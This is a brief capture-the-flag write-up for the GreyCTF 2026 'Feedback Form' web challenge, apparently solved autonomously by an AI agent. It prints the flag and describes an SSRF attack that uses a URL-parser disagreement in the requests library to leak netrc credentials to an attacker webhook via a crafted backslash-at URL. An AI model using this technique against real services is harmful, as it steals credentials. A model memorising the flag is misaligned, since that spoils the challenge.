# GreyCTF 2026 Feedback Form — Web

**Flag:** `grey{please_tell_the_truth_in_the_actual_feedback_form}`

## 1. Solve script

`writeup/submission/solve/solve.py` — single self-contained script; requires only Python stdlib + internet access to webhook.site and the challenge endpoint.

## 2. TL;DR (≤100 words)

The server calls `requests.get(attacker_url)` on links from the feedback form. `NETRC=/app/.netrc` holds the flag as a credential for `feedback.nusgreyhats.org`. In `requests 2.34.2`, netrc host lookup uses Python stdlib `urlparse`, while actual routing uses urllib3 — and the two parsers disagree on `https://<listener>\@feedback.nusgreyhats.org/<nonce>`: stdlib sees `feedback.nusgreyhats.org` and attaches Basic auth; urllib3 connects to `<listener>` instead. The flag leaks in the `Authorization` header received at an attacker-controlled webhook.

## 3. Model + time

Solved by **Codex (gpt-5.5)** in a single autonomous attempt (`attempt-codex-01`). Approximate wall-clock: one session, estimated under 15 minutes from triage to self-verified flag.

## 4. Steering / prompts

None — fully autonomous. The Codex agent was launched via the standard `solve-wave` pipeline with no human steering beyond challenge intake.
